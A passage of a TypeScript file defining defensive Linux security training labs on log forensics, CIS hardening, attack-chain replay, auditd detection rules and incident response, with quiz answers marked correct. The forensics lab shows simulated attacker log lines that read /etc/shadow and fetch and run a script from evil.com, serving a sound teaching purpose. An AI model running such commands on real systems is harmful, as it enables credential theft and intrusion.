        terminalOutput: ['[LAB] Lab Complete: Network Exposure Assessment', '[LAB] MITRE: T1071 (Application Layer Protocol)', '[LAB] Skills: ss, firewall audit, C2 detection'] }
    ]
  }
];

export const module506Labs: LabDefinition[] = [
  {
    id: 'lab-linux-506-log-forensics',
    title: 'Linux Log Forensics Investigation',
    description: 'Reconstruct a security incident using only Linux log files. Parse auth.log, syslog, and application logs to build a complete attack timeline.',
    moduleId: 506, difficulty: 'intermediate', duration: 45,
    objectives: ['Parse multiple Linux log sources', 'Build attack timeline from logs', 'Extract IOCs from log evidence', 'Prepare SOC incident documentation'],
    prerequisites: ['Module 501', 'Module 503'], passingScore: 75,
    tags: ['linux', 'logs', 'forensics', 'timeline'],
    steps: [
      { id: 0, phase: 'concept', title: 'Logs Tell the Complete Story',
        instruction: 'Linux logs are your forensic goldmine. auth.log shows who logged in, syslog shows what the system did, kern.log shows hardware/driver events, and application logs show what services processed. Combined, they reconstruct the entire attack.',
        learningOutcome: 'Understand Linux logs as forensic evidence',
        terminalOutput: ['[FORENSICS] Log sources available:', '[FORENSICS] /var/log/auth.log (847 entries today)', '[FORENSICS] /var/log/syslog (2,341 entries today)', '[FORENSICS] /var/log/nginx/access.log (15,234 entries)', '[FORENSICS] /var/log/nginx/error.log (23 entries)'] },
      { id: 1, phase: 'hands_on', title: 'Find Initial Access',
        instruction: 'The incident started around 02:00 IST. Filter auth.log:\n\ngrep "02:" /var/log/auth.log | head -20\n\nFeb 10 02:14:03 web-01 sshd[3421]: Accepted publickey for deploy from 10.0.1.50\nFeb 10 02:14:18 web-01 sudo: deploy : COMMAND=/usr/bin/apt update\nFeb 10 02:31:45 web-01 sshd[3489]: Accepted password for admin from 203.0.113.45\n\nWhich login is suspicious?',
        validation: {
          type: 'select',
          options: [
            { id: 'admin', label: 'admin login from 203.0.113.45 — external IP with password auth at 02:31', isCorrect: true },
            { id: 'deploy', label: 'deploy login from 10.0.1.50 — internal IP with key auth', isCorrect: false },
            { id: 'both', label: 'Both are suspicious', isCorrect: false },
            { id: 'neither', label: 'Neither is suspicious', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Password auth from an external IP at 02:31 is suspicious. The deploy login uses key auth from internal IP — that\'s expected CI/CD behavior.',
            incorrect: 'Compare: deploy uses key auth from internal 10.x. admin uses password auth from external 203.x at 2:31 AM. Which is anomalous?'
          }
        },
        learningOutcome: 'Distinguish normal from anomalous authentication events' },
      { id: 2, phase: 'hands_on', title: 'Trace Post-Access Activity',
        instruction: 'After the admin login, syslog shows:\n\n02:32:11 web-01 sudo: admin : COMMAND=/bin/cat /etc/shadow\n02:33:45 web-01 sudo: admin : COMMAND=/usr/bin/wget http://evil.com/backdoor.sh\n02:34:02 web-01 sudo: admin : COMMAND=/bin/bash /tmp/backdoor.sh\n\nWhat attack phase is this?',
        validation: {
          type: 'select',
          options: [
            { id: 'execution', label: 'Execution — downloading and running malicious payload', isCorrect: true },
            { id: 'recon', label: 'Reconnaissance — just looking around', isCorrect: false },
            { id: 'exfil', label: 'Exfiltration — stealing data', isCorrect: false },
            { id: 'normal', label: 'Normal admin activity', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! wget from an external URL + bash execution = downloading and executing a malicious script. This is the Execution phase (MITRE T1059.004).',
            incorrect: 'Reading /etc/shadow, then downloading and executing a script from an external URL is clearly malicious execution.'
          }
        },
        learningOutcome: 'Identify attack phases in log evidence',
        consequence: {
          correct: { message: 'Attack execution phase identified', terminalOutput: ['[TIMELINE] 02:31 - Initial access (password login)', '[TIMELINE] 02:32 - Credential harvesting (/etc/shadow)', '[TIMELINE] 02:33 - Payload download (wget)', '[TIMELINE] 02:34 - Payload execution (bash)'] },
          incorrect: { message: 'Missed attack execution', riskScoreChange: 10 }
        }
      },
      { id: 3, phase: 'takeaway', title: 'Lab Complete — Log Forensics',
        instruction: 'KEY LESSONS:\n✓ Combine auth.log + syslog for complete picture\n✓ Password auth from external IPs at odd hours = suspicious\n✓ wget + bash execution = payload delivery\n✓ Timeline building is critical for incident reports\n✓ Every sudo command is logged — use it for reconstruction',
        learningOutcome: 'Master Linux log-based forensic investigation',
        terminalOutput: ['[LAB] Lab Complete: Linux Log Forensics', '[LAB] MITRE: T1078 → T1059.004 → T1003', '[LAB] Skills: Log parsing, timeline analysis, IOC extraction'] }
    ]
  }
];

// Simplified stubs for remaining modules
export const module507Labs: LabDefinition[] = [{
  id: 'lab-linux-507-hardening', title: 'CIS Benchmark Hardening Lab', description: 'Apply CIS Linux benchmarks to a production server. Disable unnecessary services, configure SSH securely, and validate compliance.',
  moduleId: 507, difficulty: 'intermediate', duration: 40,
  objectives: ['Apply CIS benchmarks', 'Harden SSH', 'Disable unnecessary services', 'Verify compliance'], prerequisites: ['Module 501'], passingScore: 70,
  tags: ['linux', 'hardening', 'cis', 'compliance'],
  steps: [
    { id: 0, phase: 'concept', title: 'Default = Insecure', instruction: 'A default Linux installation has dozens of unnecessary services, permissive SSH configuration, and no audit logging. CIS Benchmarks provide a systematic hardening checklist used by enterprises worldwide.', learningOutcome: 'Understand CIS Benchmarks as a hardening framework', terminalOutput: ['[CIS] Scanning against CIS Ubuntu 22.04 Benchmark...', '[CIS] Total checks: 247', '[CIS] Passed: 89 | Failed: 158', '[CIS] Compliance: 36% — CRITICAL'] },
    { id: 1, phase: 'hands_on', title: 'SSH Hardening', instruction: 'Current SSH config allows:\n• Root login: YES\n• Password auth: YES\n• Protocol: 1 and 2\n• MaxAuthTries: 6\n\nWhat is the FIRST change?', validation: { type: 'select', options: [ { id: 'root', label: 'Disable root login (PermitRootLogin no)', isCorrect: true }, { id: 'password', label: 'Disable password auth', isCorrect: false, feedback: 'Important but disable root login first.' }, { id: 'protocol', label: 'Force Protocol 2 only', isCorrect: false }, { id: 'tries', label: 'Reduce MaxAuthTries', isCorrect: false } ], feedback: { correct: 'Correct! Disabling root SSH login is the #1 priority. Root is the highest-value target for brute force attacks.', incorrect: 'Root login is the highest risk. Attackers specifically target the root account via SSH.' } }, learningOutcome: 'Prioritize SSH hardening steps' },
    { id: 2, phase: 'takeaway', title: 'Lab Complete', instruction: 'KEY LESSONS:\n✓ Default Linux = 36% CIS compliance\n✓ SSH hardening is the first priority\n✓ Disable root login, enforce key-based auth\n✓ Every hardening step reduces attack surface', learningOutcome: 'Apply systematic Linux hardening', terminalOutput: ['[LAB] Lab Complete: CIS Benchmark Hardening', '[LAB] Skills: SSH hardening, service reduction, compliance'] }
  ]
}];

export const module508Labs: LabDefinition[] = [{
  id: 'lab-linux-508-attack-replay', title: 'Linux Attack Chain Replay', description: 'Observe a complete Linux attack chain in replay mode — from SSH brute force through privilege escalation to data exfiltration. Map each phase to MITRE ATT&CK.',
  moduleId: 508, difficulty: 'advanced', duration: 45,
  objectives: ['Observe complete attack chain', 'Map techniques to MITRE ATT&CK', 'Identify evidence at each phase', 'Build detection rules'], prerequisites: ['Module 503', 'Module 506'], passingScore: 75,
  tags: ['linux', 'attack-chain', 'mitre', 'detection'],
  steps: [
    { id: 0, phase: 'concept', title: 'The Linux Kill Chain', instruction: 'Attackers follow predictable patterns: Initial Access (SSH brute force/exploit) → Execution (payload download) → Persistence (cron/systemd) → Privilege Escalation (sudo/SUID) → Defense Evasion (log tampering) → Exfiltration (DNS tunnel/encrypted channel). Each phase leaves detectable evidence.', learningOutcome: 'Understand the Linux-specific kill chain', terminalOutput: ['[REPLAY] Loading attack recording: Operation Shadowstrike', '[REPLAY] Duration: 47 minutes', '[REPLAY] Phases: 6', '[REPLAY] Mode: READ-ONLY observation'] },
    { id: 1, phase: 'hands_on', title: 'Identify the Initial Access', instruction: 'Replay shows:\n\n02:00-02:28: 2,341 failed SSH attempts (root, admin, ubuntu)\n02:28:45: Successful login as "ubuntu" with password "ubuntu123"\n\nWhat MITRE technique is this?', validation: { type: 'select', options: [ { id: 'brute', label: 'T1110.001 — Brute Force: Password Guessing', isCorrect: true }, { id: 'spray', label: 'T1110.003 — Password Spraying', isCorrect: false }, { id: 'stuff', label: 'T1110.004 — Credential Stuffing', isCorrect: false }, { id: 'exploit', label: 'T1190 — Exploit Public-Facing Application', isCorrect: false } ], feedback: { correct: 'Correct! Multiple passwords against multiple accounts = brute force password guessing (T1110.001).', incorrect: 'Multiple attempts against multiple accounts with different passwords = brute force guessing.' } }, learningOutcome: 'Map attack techniques to MITRE ATT&CK' },
    { id: 2, phase: 'takeaway', title: 'Lab Complete', instruction: 'KEY LESSONS:\n✓ Attacks follow predictable phases\n✓ Each phase leaves evidence in logs\n✓ MITRE ATT&CK provides standard classification\n✓ Detection rules target specific technique indicators', learningOutcome: 'Map Linux attacks to MITRE framework', terminalOutput: ['[LAB] Lab Complete: Attack Chain Replay', '[LAB] MITRE Chain: T1110.001 → T1059.004 → T1053.003 → T1548.003 → T1070.002 → T1048'] }
  ]
}];

export const module509Labs: LabDefinition[] = [{
  id: 'lab-linux-509-detection-engineering', title: 'Linux Detection Engineering', description: 'Build detection rules for common Linux attacks using auditd and custom log analysis. Create alerts that feed directly into the SOC.',
  moduleId: 509, difficulty: 'advanced', duration: 40,
  objectives: ['Configure auditd rules', 'Build detection logic', 'Test against attack scenarios', 'Integrate with SOC alerting'], prerequisites: ['Module 506', 'Module 508'], passingScore: 75,
  tags: ['linux', 'detection', 'auditd', 'engineering'],
  steps: [
    { id: 0, phase: 'concept', title: 'Detection Engineering on Linux', instruction: 'Detection engineering is proactive security — building rules that automatically alert when attack techniques are used. On Linux, auditd captures system calls, file access, and command execution. Combined with log analysis rules, you create an automated detection layer.', learningOutcome: 'Understand detection engineering principles', terminalOutput: ['[DETECTION] Auditd: System call monitoring', '[DETECTION] FIM: File integrity monitoring', '[DETECTION] Custom: grep/awk-based log rules', '[DETECTION] SIEM: Forwarded to enterprise platform'] },
    { id: 1, phase: 'hands_on', title: 'Write an Auditd Rule', instruction: 'You want to detect when anyone reads /etc/shadow (password hashes). Which auditd rule?\n\n-w /etc/shadow -p r -k shadow_read\n-w /etc/shadow -p wa -k shadow_write\n-a always,exit -S execve -k commands\n-w /tmp -p x -k tmp_exec', validation: { type: 'select', options: [ { id: 'read', label: '-w /etc/shadow -p r -k shadow_read', isCorrect: true }, { id: 'write', label: '-w /etc/shadow -p wa -k shadow_write', isCorrect: false, feedback: 'This watches for writes, not reads. Attackers READ shadow to extract hashes.' }, { id: 'execve', label: '-a always,exit -S execve -k commands', isCorrect: false, feedback: 'This logs all command execution — useful but not specific to shadow file.' }, { id: 'tmp', label: '-w /tmp -p x -k tmp_exec', isCorrect: false, feedback: 'This monitors /tmp execution, not shadow file access.' } ], feedback: { correct: 'Correct! -w watches the file, -p r monitors read access, -k tags the log entry for easy searching.', incorrect: 'You want to detect reads (-p r) on /etc/shadow. The -w flag watches the specific file path.' } }, learningOutcome: 'Write auditd rules for security monitoring' },
    { id: 2, phase: 'takeaway', title: 'Lab Complete', instruction: 'KEY LESSONS:\n✓ Auditd monitors system calls and file access\n✓ Detection rules must be specific to reduce noise\n✓ Key files to monitor: /etc/shadow, /etc/passwd, sudoers\n✓ Tag rules with -k for easy SIEM correlation', learningOutcome: 'Build Linux detection rules', terminalOutput: ['[LAB] Lab Complete: Detection Engineering', '[LAB] Skills: Auditd configuration, rule writing, SIEM integration'] }
  ]
}];

export const module510Labs: LabDefinition[] = [{
  id: 'lab-linux-510-incident-response', title: 'Full Linux Incident Response', description: 'Respond to a live incident on a production Linux web server. From initial alert through evidence collection, containment, forensic analysis, and CERT-In reporting.',
  moduleId: 510, difficulty: 'advanced', duration: 50,
  objectives: ['Execute structured IR on Linux', 'Collect volatile evidence', 'Contain without destroying evidence', 'File CERT-In incident report'], prerequisites: ['Module 506', 'Module 508', 'Module 509'], passingScore: 80,
  tags: ['linux', 'incident-response', 'forensics', 'cert-in'],
  steps: [
    { id: 0, phase: 'concept', title: 'Linux IR Methodology', instruction: 'When a Linux server is compromised, every second matters. You must: 1) Collect volatile evidence first (memory, processes, connections), 2) Contain without destroying evidence (don\'t reboot!), 3) Analyze logs and artifacts, 4) Determine scope and impact, 5) Report to CERT-In within 6 hours.', learningOutcome: 'Apply structured IR methodology to Linux', terminalOutput: ['[SOC] CRITICAL ALERT: Outbound C2 detected', '[SOC] Server: PROD-WEB-04 (Production)', '[SOC] Connection: 185.220.101.45:443 (Tor exit)', '[SOC] Action required: IMMEDIATE'] },
    { id: 1, phase: 'hands_on', title: 'Volatile Evidence First', instruction: 'You have SSH access to the compromised server. What do you collect FIRST?\n\n• Current processes and network connections\n• Disk image\n• Application configuration files\n• User home directories', validation: { type: 'select', options: [ { id: 'volatile', label: 'Processes and network connections — volatile data disappears on reboot', isCorrect: true }, { id: 'disk', label: 'Disk image — preserves all data', isCorrect: false, feedback: 'Disk data persists. Volatile data (memory, connections) must be captured first.' }, { id: 'config', label: 'Configuration files', isCorrect: false }, { id: 'home', label: 'User home directories', isCorrect: false } ], feedback: { correct: 'Correct! Order of volatility: 1) Memory/processes, 2) Network connections, 3) Running config, 4) Disk. Volatile data is lost on reboot.', incorrect: 'Volatile data (processes, connections, memory) disappears on reboot. Capture it FIRST.' } }, learningOutcome: 'Prioritize evidence collection by volatility' },
    { id: 2, phase: 'hands_on', title: 'Containment Decision', instruction: 'The server is actively exfiltrating data. You need to contain it. Options:\n\n• Shut down the server immediately\n• Block the C2 IP at the firewall\n• Unplug the network cable\n• Isolate the VLAN at the switch', validation: { type: 'select', options: [ { id: 'firewall', label: 'Block C2 IP at firewall — stops exfiltration, preserves evidence', isCorrect: true }, { id: 'shutdown', label: 'Shutdown — stops everything but destroys volatile evidence', isCorrect: false, feedback: 'Shutdown destroys memory, process state, and active connections.' }, { id: 'unplug', label: 'Unplug network — brute force containment', isCorrect: false, feedback: 'Works but may alert attacker and loses network state.' }, { id: 'vlan', label: 'Isolate VLAN — affects other servers too', isCorrect: false, feedback: 'Collateral impact on other production servers.' } ], feedback: { correct: 'Correct! Firewall block is surgical — stops the specific C2 channel while keeping the server running for evidence collection.', incorrect: 'Containment should be surgical. Block the specific threat without destroying evidence or causing collateral damage.' } }, learningOutcome: 'Make appropriate containment decisions' },
    { id: 3, phase: 'takeaway', title: 'Lab Complete — Full IR',
      instruction: 'KEY LESSONS:\n✓ Volatile evidence first — always\n✓ Never reboot a compromised system before collecting evidence\n✓ Firewall-based containment preserves evidence\n✓ CERT-In requires reporting within 6 hours\n✓ Document EVERYTHING for the incident report', learningOutcome: 'Execute complete Linux incident response', terminalOutput: ['[LAB] Lab Complete: Full Linux Incident Response', '[LAB] MITRE: Detection → Containment → Eradication → Recovery', '[LAB] Skills: Evidence collection, containment, CERT-In reporting', '[LAB] Achievement: Linux IR Responder 🏆'] }
  ]
}];
